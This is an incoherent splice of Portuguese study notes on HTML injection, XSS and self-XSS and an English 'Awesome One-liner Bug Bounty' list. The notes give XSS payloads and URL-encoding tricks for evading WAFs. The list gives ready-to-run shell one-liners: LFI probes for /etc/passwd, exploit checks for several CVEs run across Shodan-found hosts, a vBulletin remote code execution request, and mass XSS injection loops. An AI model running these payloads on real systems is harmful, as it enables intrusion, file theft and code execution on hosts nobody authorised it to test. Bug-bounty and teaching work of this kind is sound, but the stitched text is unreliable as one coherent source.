* **Phishing Local:** Inserir elementos falsos na página (como um formulário de login falso) para tentar roubar credenciais. O usuário confia na página porque a URL na barra de endereços é a do site legítimo.
* **Porta de Entrada para XSS (Cross-Site Scripting):** Embora o HTML Injection não execute código JavaScript por padrão, se o atacante conseguir injetar tags como `<script>` ou *handlers* de eventos (como `onerror` em uma imagem), o ataque se torna uma vulnerabilidade **XSS**, permitindo a execução de JavaScript.

| Tipo de Injeção | Foco Principal | Consequência |
| :--- | :--- | :--- |
| **HTML Injection** | Estrutura e Aparência (`<tag>`) | Alteração visual, Phishing, Defacement. |
| **XSS** | Código JavaScript (`<script>`) | Roubo de sessão (cookies), Redirecionamento, Ataques no cliente. |

### XSS (Cross-Site Scripting)

O Cross-Site Scripting (XSS) é uma vulnerabilidade de injeção que permite a um atacante injetar scripts maliciosos (geralmente JavaScript) em páginas web visualizadas por outros usuários.

O navegador da vítima não consegue distinguir o script malicioso do código legítimo do site e o executa no contexto da sessão do usuário.

Consequências Principais

    Roubo de Sessão (Cookies): O atacante pode roubar o cookie de sessão do usuário, permitindo que ele se passe pela vítima na aplicação (session hijacking).

    Keylogging: Captura de tudo o que o usuário digita na página.

    Phishing e Defacement: Alterar a página para exibir formulários falsos de login ou mensagens maliciosas.

Os Três Tipos Principais de XSS

Existem três categorias principais de XSS, dependendo de como o payload (o código malicioso) é entregue ao navegador da vítima:
Tipo de XSS	Onde o Payload é Armazenado	Como o Payload é Entregue
1. Refletido (Reflected)	Não é armazenado; é refletido na resposta.	É enviado à vítima via um link malicioso.
2. Armazenado (Stored)	No servidor (banco de dados, sistema de arquivos).	O servidor armazena e entrega a todos os usuários que acessam a página.
3. Baseado em DOM (DOM-Based)	No navegador (lado do cliente).	A vulnerabilidade reside no código JavaScript do lado do cliente que processa a entrada.

#### XSS Refletido (Reflected XSS)

É o tipo mais comum. O payload é enviado para a aplicação web em uma requisição HTTP e, em seguida, refletido imediatamente na resposta HTTP enviada de volta ao usuário.

Mecanismo

    Injeção: O atacante cria um URL malicioso que contém o script injetado, geralmente em um parâmetro de busca.

    Engenharia Social: O atacante envia o link malicioso para a vítima (via e-mail, chat, etc.).

    Reflexão: A vítima clica no link, enviando a requisição maliciosa ao servidor. O servidor pega a entrada (o script) e a inclui na resposta HTML sem codificação.

    Execução: O navegador da vítima recebe o HTML contaminado e executa o script injetado.

Exemplo de Payload Típico:

Um site de busca que exibe o termo buscado na página:
Snippet de código

#### O atacante anexa um script ao parâmetro 'q' (query)
http://site-vulneravel.com/busca?q=<script>alert('XSS Refletido!');</script>

Se o servidor simplesmente responder: Você buscou por <script>alert('XSS Refletido!');</script>, o navegador executará o JavaScript.

#### XSS Armazenado (Stored XSS)

Também conhecido como XSS Persistente, é o tipo mais perigoso, pois o payload é armazenado de forma permanente no servidor da aplicação (ex: em um banco de dados).

Mecanismo

    Injeção: O atacante insere o payload em um campo que é salvo permanentemente, como um comentário de blog, postagem em fórum ou nome de perfil.

    Armazenamento: O servidor armazena o script malicioso.

    Execução: Qualquer usuário que visualize a página que carrega o conteúdo armazenado (incluindo administradores) terá o script executado em seu navegador, sem precisar clicar em nenhum link.

### XSS Baseado em DOM (DOM-Based XSS)

Este tipo é único porque a vulnerabilidade reside inteiramente no lado do cliente (no código JavaScript que manipula o Document Object Model - DOM do navegador).

Mecanismo

    Entrada e Saída no Cliente: O payload malicioso é injetado, mas a falha acontece quando o JavaScript da página lê dados controlados pelo usuário (ex: a URL atual) e, em seguida, grava esses dados, de forma insegura, no DOM da página.

    O Servidor é Limpo: O servidor nunca vê a entrada maliciosa, pois o ataque acontece inteiramente após o carregamento da página no navegador da vítima.

Exemplo: Um script que lê um parâmetro da URL (location.hash) e o escreve diretamente na página usando document.write() sem sanitização.

### SELFXSS (Self-Cross-Site Scripting)

O Self-XSS (XSS Próprio) não é uma vulnerabilidade que um atacante pode explorar contra outros usuários; é uma tática de engenharia social usada para enganar o próprio usuário a executar um código XSS em seu próprio navegador.

O alvo não é o servidor ou outro usuário, mas o próprio indivíduo que está sendo atacado.

Por que o Self-XSS Existe?

Muitas aplicações web modernas implementaram proteções robustas contra XSS Refletido e Armazenado. No entanto, algumas aplicações podem ter pontos de injeção que só funcionam se o código for inserido pelo próprio usuário em seu navegador.

O objetivo do atacante é persuadir a vítima a desativar essas proteções ou injetar o script manualmente em locais como a Console do Desenvolvedor (Developer Console, acessada por F12).

O Ataque de Engenharia Social (Mecanismo)

O ataque de Self-XSS tem o seguinte fluxo:

    A Isca: O atacante encontra uma vítima e a convence de que ele descobriu um "hack secreto" que lhe permitirá obter algo valioso (ex: moedas grátis em um jogo, um código de cupom, acesso a recursos premium, etc.).

    As Instruções: O atacante instrui a vítima a seguir passos específicos e técnicos, como:

        Abrir a Console do Desenvolvedor (geralmente pressionando F12).

        Colar (Paste) um longo e complexo código JavaScript fornecido pelo atacante na console.

        Pressionar Enter para executá-lo.

    O Resultado: O código JavaScript que a vítima executa em seu próprio navegador é, na verdade, malicioso. Ele pode roubar o token de sessão ou cookies do usuário e enviá-los para o servidor do atacante.

Excelente, vamos detalhar as ferramentas de teste de XSS e o conceito de URL Encoding, que é fundamental para a exploração de vulnerabilidades.

---

### Ferramenta: XSStrike

O **XSStrike** é uma das ferramentas de código aberto mais populares para detecção e exploração automática de vulnerabilidades de **Cross-Site Scripting (XSS)**. Ele é notável por sua capacidade de testar múltiplos *payloads*, detectar e tentar ignorar filtros do lado do servidor e usar um *fuzzer* avançado.

#### Modo de Uso (Comandos)

O XSStrike é executado via linha de comando em Python 3.

| Comando | Função | Descrição |
| :--- | :--- | :--- |
| `python3 xsstrike.py -u [URL_ALVO]` | **Análise Automática** | O comando básico. O XSStrike tenta descobrir parâmetros injetáveis na URL fornecida, executa uma análise de contexto e insere *payloads* XSS automaticamente. |
| `python3 xsstrike.py -u [URL_ALVO] --params` | **Análise de Parâmetros** | Útil quando você deseja que o XSStrike pesquise por *todos* os parâmetros (GET e POST, incluindo cabeçalhos) na requisição, em vez de focar apenas nos parâmetros visíveis da URL. |
| `python3 xsstrike.py -u [URL_ALVO] --fuzzer` | **Modo Fuzzer** | Tenta *payloads* ainda mais complexos e aleatórios, especialmente projetados para burlar filtros e WAFs (Web Application Firewalls). |
| `python3 xsstrike.py -u [URL_ALVO] --data [POST_DATA]` | **Teste POST** | Usado para testar um formulário ou endpoint que utiliza o método POST, passando os dados do formulário como argumento (ex: `--data "user=test&pass=123"`). |

**Exemplo de Execução Simples:**

```bash
# O XSStrike irá analisar o parâmetro 'q' e tentar injetar scripts.
python3 xsstrike.py -u "http://site-vulneravel.com/busca?q=teste"
```

-----

### URL Encode (Codificação de URL)

A codificação de URL (ou *percent encoding*) é um mecanismo usado para traduzir caracteres que têm um significado especial em URLs (como `?`, `&`, `/`, `=`) ou caracteres não-ASCII (como acentos) para um formato seguro que pode ser transmitido pela internet.

#### O que é?

Na codificação, cada byte de um caractere especial é substituído por um símbolo de porcentagem (`%`) seguido por dois dígitos hexadecimais (o valor do byte).

| Caractere Original | Significado na URL | Codificação URL (Percent Encoding) |
| :--- | :--- | :--- |
| `<` | (Início de tag HTML/XML) | `%3C` |
| `>` | (Fim de tag HTML/XML) | `%3E` |
| `"` | (Delimitador de string) | `%22` |
| `     ` (Espaço) | (Separador) | `%20` ou `+` |
| `/` | (Separador de diretório) | `%2F` |

#### Importância para Ataques Web

A codificação de URL é crucial para ataques como **XSS**, **LFI** e **Path Traversal**, por dois motivos principais:

1.  **Transporte Seguro:** Ela garante que os caracteres especiais do seu *payload* cheguem ao servidor intactos, sem serem interpretados incorretamente como parte da estrutura da URL.

      * **Exemplo:** Se você injeta `?q=<script>`, o navegador codifica o `<` como `%3C`, garantindo que o servidor o veja exatamente como `%3Cscript%3E`.

2.  **Burlar Filtros (Evasão):** Muitos filtros de segurança (incluindo WAFs) são projetados para procurar *strings* específicas não codificadas, como `alert` ou `<script>`.

      * Um atacante pode usar a codificação total ou parcial para burlar o filtro:
          * Em vez de `alert(1)`, ele tenta `aLert(1)` (mudança de caixa).
          * Em vez de `<script>`, ele tenta `%3cscript%3e` ou codificações duplas como `%253c` para passar por filtros mal configurados que decodificam apenas uma vez.

**Exemplo de Injeção XSS Codificada:**

Em vez de injetar o script na forma de texto:
`q=<script>alert(1)</script>`

O atacante envia o *payload* totalmente codificado na URL:
`q=%3cscript%3ealert(1)%3c%2fscript%3e`

# Awesome One-liner Bug Bounty [![Awesome](https://awesome.re/badge-flat2.svg)](https://awesome.re)
> A collection of awesome one-liner scripts especially for bug bounty.

This repository stores and houses various one-liner for bug bounty tips provided by me as well as contributed by the community. Your contributions and suggestions are heartily♥ welcome.

## Definitions

This section defines specific terms or placeholders that are used throughout one-line command/scripts.

- 1.1. "**HOST**" defines one hostname, (sub)domain, or IP address, e.g. replaced by `internal.host`, `domain.tld`, `sub.domain.tld`, or `127.0.0.1`.
- 1.2. "**HOSTS.txt**" contains criteria 1.1 with more than one in file.
- 2.1. "**URL**" definitely defines the URL, e.g. replaced by `http://domain.tld/path/page.html` or somewhat starting with HTTP/HTTPS protocol.
- 2.2. "**URLS.txt**" contains criteria 2.1 with more than one in file.
- 3.1. "**FILE.txt**" or "**FILE**`{N}`**.txt**" means the files needed to run the command/script according to its context and needs.
- 4.1. "**OUT.txt**" or "**OUT**`{N}`**.txt**" means the file as the target storage result will be the command that is executed.

---

### Local File Inclusion
> @dwisiswant0

```bash
gau HOST | gf lfi | qsreplace "/etc/passwd" | xargs -I% -P 25 sh -c 'curl -s "%" 2>&1 | grep -q "root:x" && echo "VULN! %"'
```

### Open-redirect
> @dwisiswant0

```bash
export LHOST="URL"; gau $1 | gf redirect | qsreplace "$LHOST" | xargs -I % -P 25 sh -c 'curl -Is "%" 2>&1 | grep -q "Location: $LHOST" && echo "VULN! %"'
```

> @N3T_hunt3r
```bash
cat URLS.txt | gf url | tee url-redirect.txt && cat url-redirect.txt | parallel -j 10 curl --proxy http://127.0.0.1:8080 -sk > /dev/null
```

### XSS
> @cihanmehmet

```bash
gospider -S URLS.txt -c 10 -d 5 --blacklist ".(jpg|jpeg|gif|css|tif|tiff|png|ttf|woff|woff2|ico|pdf|svg|txt)" --other-source | grep -e "code-200" | awk '{print $5}'| grep "=" | qsreplace -a | dalfox pipe | tee OUT.txt
```

> @fanimalikhack

```bash
waybackurls HOST | gf xss | sed 's/=.*/=/' | sort -u | tee FILE.txt && cat FILE.txt | dalfox -b YOURS.xss.ht pipe > OUT.txt
```

> @oliverrickfors

```bash
cat HOSTS.txt | getJS | httpx --match-regex "addEventListener\((?:'|\")message(?:'|\")"
```

### Prototype Pollution
> @R0X4R

```bash
subfinder -d HOST -all -silent | httpx -silent -threads 300 | anew -q FILE.txt && sed 's/$/\/?__proto__[testparam]=exploit\//' FILE.txt | page-fetch -j 'window.testparam == "exploit"? "[VULNERABLE]" : "[NOT VULNERABLE]"' | sed "s/(//g" | sed "s/)//g" | sed "s/JS //g" | grep "VULNERABLE"
```

### CVE-2020-5902
> @Madrobot_

```bash
shodan search http.favicon.hash:-335242539 "3992" --fields ip_str,port --separator " " | awk '{print $1":"$2}' | while read host do ;do curl --silent --path-as-is --insecure "https://$host/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd" | grep -q root && \printf "$host \033[0;31mVulnerable\n" || printf "$host \033[0;32mNot Vulnerable\n";done
```

### CVE-2020-3452
> @vict0ni

```bash
while read LINE; do curl -s -k "https://$LINE/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../" | head | grep -q "Cisco" && echo -e "[${GREEN}VULNERABLE${NC}] $LINE" || echo -e "[${RED}NOT VULNERABLE${NC}] $LINE"; done < HOSTS.txt
```

### CVE-2022-0378
> @7h3h4ckv157

```bash
cat URLS.txt | while read h do; do curl -sk "$h/module/?module=admin%2Fmodules%2Fmanage&id=test%22+onmousemove%3dalert(1)+xx=%22test&from_url=x"|grep -qs "onmouse" && echo "$h: VULNERABLE"; done
```

### vBulletin 5.6.2 - 'widget_tabbedContainer_tab_panel' Remote Code Execution
> @Madrobot_

```bash
shodan search http.favicon.hash:-601665621 --fields ip_str,port --separator " " | awk '{print $1":"$2}' | while read host do ;do curl -s http://$host/ajax/render/widget_tabbedcontainer_tab_panel -d 'subWidgets[0][template]=widget_php&subWidgets[0][config][code]=phpinfo();' | grep -q phpinfo && \printf "$host \033[0;31mVulnerable\n" || printf "$host \033[0;32mNot Vulnerable\n";done;
```

### Find JavaScript Files
> @D0cK3rG33k

```bash
assetfinder --subs-only HOST | gau | egrep -v '(.css|.png|.jpeg|.jpg|.svg|.gif|.wolf)' | while read url; do vars=$(curl -s $url | grep -Eo "var [a-zA-Zo-9_]+" | sed -e 's, 'var','"$url"?',g' -e 's/ //g' | grep -v '.js' | sed 's/.*/&=xss/g'):echo -e "\e[1;33m$url\n" "\e[1;32m$vars"; done
```

### Extract Endpoints from JavaScript
> @renniepak

```bash
cat FILE.js | grep -oh "\"\/[a-zA-Z0-9_/?=&]*\"" | sed -e 's/^"//' -e 's/"$//' | sort -u
```

### Get CIDR & Org Information from Target Lists
> @steve_mcilwain

```bash
for HOST in $(cat HOSTS.txt);do echo $(for ip in $(dig a $HOST +short); do whois $ip | grep -e "CIDR\|Organization" | tr -s " " | paste - -; d
one | uniq); done
```

### Get Subdomains from RapidDNS.io
> @andirrahmani1

```bash
export host="HOST" ; curl -s "https://rapiddns.io/subdomain/$host?full=1#result" | grep -e "<td>.*$host</td>" | grep -oP '(?<=<td>)[^<]+' | sort -u
```

### Get Subdomains from BufferOver.run
> @\_ayoubfathi\_

```bash
curl -s https://dns.bufferover.run/dns?q=.HOST.com | jq -r .FDNS_A[] | cut -d',' -f2 | sort -u
```

> @AnubhavSingh_
```bash
export domain="HOST"; curl "https://tls.bufferover.run/dns?q=$domain" | jq -r .Results'[]' | rev | cut -d ',' -f1 | rev | sort -u | grep "\.$domain"
```

### Get Subdomains from Riddler.io
> @pikpikcu

```bash
curl -s "https://riddler.io/search/exportcsv?q=pld:HOST" | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u 
```

### Get Subdomains from VirusTotal
> @pikpikcu

```bash
curl -s "https://www.virustotal.com/ui/domains/HOST/subdomains?limit=40" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u
```

### Get Subdomain with cyberxplore
> @pikpikcu

```
curl https://subbuster.cyberxplore.com/api/find?domain=HOST -s | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+" 
```

### Get Subdomains from CertSpotter
> @caryhooper

```bash
curl -s "https://certspotter.com/api/v1/issuances?domain=HOST&include_subdomains=true&expand=dns_names" | jq .[].dns_names | grep -Po "(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u 
```

### Get Subdomains from Archive
> @pikpikcu

```bash
curl -s "http://web.archive.org/cdx/search/cdx?url=*.HOST/*&output=text&fl=original&collapse=urlkey" | sed -e 's_https*://__' -e "s/\/.*//" | sort -u
```

### Get Subdomains from JLDC
> @pikpikcu

```bash
curl -s "https://jldc.me/anubis/subdomains/HOST" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sort -u
```

### Get Subdomains from securitytrails
> @pikpikcu

```bash
curl -s "https://securitytrails.com/list/apex_domain/HOST" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | grep ".HOST" | sort -u
```

### Bruteforcing Subdomain using DNS Over 
> @pikpikcu

```
while read sub; do echo "https://dns.google.com/resolve?name=$sub.HOST&type=A&cd=true" | parallel -j100 -q curl -s -L --silent  | grep -Po '[{\[]{1}([,:{}\[\]0-9.\-+Eaeflnr-u \n\r\t]|".*?")+[}\]]{1}' | jq | grep "name" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | grep ".HOST" | sort -u ; done < FILE.txt
```

### Get Subdomains With sonar.omnisint.io
> @pikpikcu

```
curl --silent https://sonar.omnisint.io/subdomains/HOST | grep -oE "[a-zA-Z0-9._-]+\.HOST" | sort -u 
```

### Get Subdomains With synapsint.com
> @pikpikcu

```
curl --silent -X POST https://synapsint.com/report.php -d "name=https%3A%2F%2FHOST" | grep -oE "[a-zA-Z0-9._-]+\.HOST" | sort -u 
```

### Get Subdomains from crt.sh
> @vict0ni

```bash
curl -s "https://crt.sh/?q=%25.HOST&output=json" | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u
```

### Sort & Tested Domains from Recon.dev
> @stokfedrik

```bash
curl "https://recon.dev/api/search?key=apikey&domain=HOST" |jq -r '.[].rawDomains[]' | sed 's/ //g' | sort -u | httpx -silent
```

### Subdomain Bruteforcer with FFUF
> @GochaOqradze

```bash
ffuf -u https://FUZZ.HOST -w FILE.txt -v | grep "| URL |" | awk '{print $4}'
```

### Find Allocated IP Ranges for ASN from IP Address
> wains.be

```bash
whois -h whois.radb.net -i origin -T route $(whois -h whois.radb.net IP | grep origin: | awk '{print $NF}' | head -1) | grep -w "route:" | awk '{print $NF}' | sort -n
```

### Extract IPs from a File
> @emenalf

```bash
grep -E -o '(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)' file.txt
```

### Ports Scan without CloudFlare
> @dwisiswant0

```bash
subfinder -silent -d HOST | filter-resolved | cf-check | sort -u | naabu -rate 40000 -silent -verify | httprobe
```

### Create Custom Wordlists
> @tomnomnom

```bash
gau HOST | unfurl -u keys | tee -a FILE1.txt; gau HOST | unfurl -u paths | tee -a FILE2.txt; sed 's#/#\n#g' FILE2.txt | sort -u | tee -a FILE1.txt | sort -u; rm FILE2.txt  | sed -i -e 's/\.css\|\.png\|\.jpeg\|\.jpg\|\.svg\|\.gif\|\.wolf\|\.bmp//g' FILE1.txt
```

```bash
cat HOSTS.txt | httprobe | xargs curl | tok | tr '[:upper:]' '[:lower:]' | sort -u | tee -a FILE.txt  
```

### Extracts Juicy Informations
> @Prial Islam Khan

```bash
for sub in $(cat HOSTS.txt); do gron "https://otx.alienvault.com/otxapi/indicator/hostname/url_list/$sub?limit=100&page=1" | grep "\burl\b" | gron --ungron | jq | egrep -wi 'url' | awk '{print $2}' | sed 's/"//g'| sort -u | tee -a OUT.txt  ;done
```

### Find Subdomains TakeOver
> @hahwul

```bash
subfinder -d HOST >> FILE; assetfinder --subs-only HOST >> FILE; amass enum -norecursive -noalts -d HOST >> FILE; subjack -w FILE -t 100 -timeout 30 -ssl -c $GOPATH/src/github.com/haccer/subjack/fingerprints.json -v 3 >> takeover ; 
```

### Dump Custom URLs from ParamSpider
> @hahwul

```bash
cat HOSTS.txt | xargs -I % python3 paramspider.py -l high -o ./OUT/% -d %;
```

### URLs Probing with cURL + Parallel
> @akita_zen

```bash
cat HOSTS.txt | parallel -j50 -q curl -w 'Status:%{http_code}\t  Size:%{size_download}\t %{url_effective}\n' -o /dev/null -sk
```

### Dump In-scope Assets from `chaos-bugbounty-list`
> @dwisiswant0

```bash
curl -sL https://github.com/projectdiscovery/public-bugbounty-programs/raw/master/chaos-bugbounty-list.json | jq -r '.programs[].domains | to_entries | .[].value'
```

### Dump In-scope Assets from `bounty-targets-data`
> @dwisiswant0

#### HackerOne Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/blob/master/data/hackerone_data.json?raw=true | jq -r '.[].targets.in_scope[] | [.asset_identifier, .asset_type] | @tsv'
```

#### BugCrowd Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/raw/master/data/bugcrowd_data.json | jq -r '.[].targets.in_scope[] | [.target, .type] | @tsv'
```

#### Intigriti Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/raw/master/data/intigriti_data.json | jq -r '.[].targets.in_scope[] | [.endpoint, .type] | @tsv'
```

#### YesWeHack Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/raw/master/data/yeswehack_data.json | jq -r '.[].targets.in_scope[] | [.target, .type] | @tsv'
```

#### HackenProof Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/raw/master/data/hackenproof_data.json | jq -r '.[].targets.in_scope[] | [.target, .type, .instruction] | @tsv'
```

#### Federacy Programs

```bash
curl -sL https://github.com/arkadiyt/bounty-targets-data/raw/master/data/federacy_data.json | jq -r '.[].targets.in_scope[] | [.target, .type] | @tsv'
```

### Dump URLs from sitemap.xml
> @healthyoutlet

```bash
curl -s http://HOST/sitemap.xml | xmllint --format - | grep -e 'loc' | sed -r 's|</?loc>||g'
```

### Pure Bash Linkfinder
> @ntrzz

```bash
curl -s $1 | grep -Eo "(http|https)://[a-zA-Z0-9./?=_-]*" | sort | uniq | grep ".js" > FILE.txt; while IFS= read link; do python linkfinder.py -i "$link" -o cli; done < FILE.txt | grep $2 | grep -v $3 | sort -n | uniq; rm -rf FILE.txt
```

### Extract Endpoints from swagger.json
> @zer0pwn

```bash
curl -s https://HOST/v2/swagger.json | jq '.paths | keys[]'
```

### CORS Misconfiguration
> @manas_hunter

```bash
site="URL"; gau "$site" | while read url; do target=$(curl -sIH "Origin: https://evil.com" -X GET $url) | if grep 'https://evil.com'; then [Potentional CORS Found] echo $url; else echo Nothing on "$url"; fi; done
```

### Find Hidden Servers and/or Admin Panels
> @rez0__

```bash
ffuf -c -u URL -H "Host: FUZZ" -w FILE.txt 
```

### Recon Using api.recon.dev
> @z0idsec

```bash
curl -s -w "\n%{http_code}" https://api.recon.dev/search?domain=HOST | jg .[].domain
```

### Find Live Host/Domain/Assets
> @_YashGoti_

```bash
subfinder -d HOST -silent | httpx -silent -follow-redirects -mc 200 | cut -d '/' -f3 | sort -u
```

### XSS without gf
> @HacktifyS

```bash
waybackurls HOST | grep '=' | qsreplace '"><script>alert(1)</script>' | while read host do ; do curl -sk --path-as-is "$host" | grep -qs "<script>alert(1)</script>" && echo "$host is vulnerable"; done
```

### Get Subdomains from IPs
> @laughface809

```bash
python3 hosthunter.py HOSTS.txt > OUT.txt
```

### Gather Domains from Content-Security-Policy
> @geeknik

```bash
curl -vs URL --stderr - | awk '/^content-security-policy:/' | grep -Eo "[a-zA-Z0-9./?=_-]*" |  sed -e '/\./!d' -e '/[^A-Za-z0-9._-]/d' -e 's/^\.//' | sort -u
```

### Nmap IP:PORT Parser Piped to HTTPX
> @dwisiswant0

```bash
nmap -v0 HOST -oX /dev/stdout | jc --xml -p | jq -r '.nmaprun.host | (.address["@addr"] + ":" + .ports.port[]["@portid"])' | httpx --silent
```
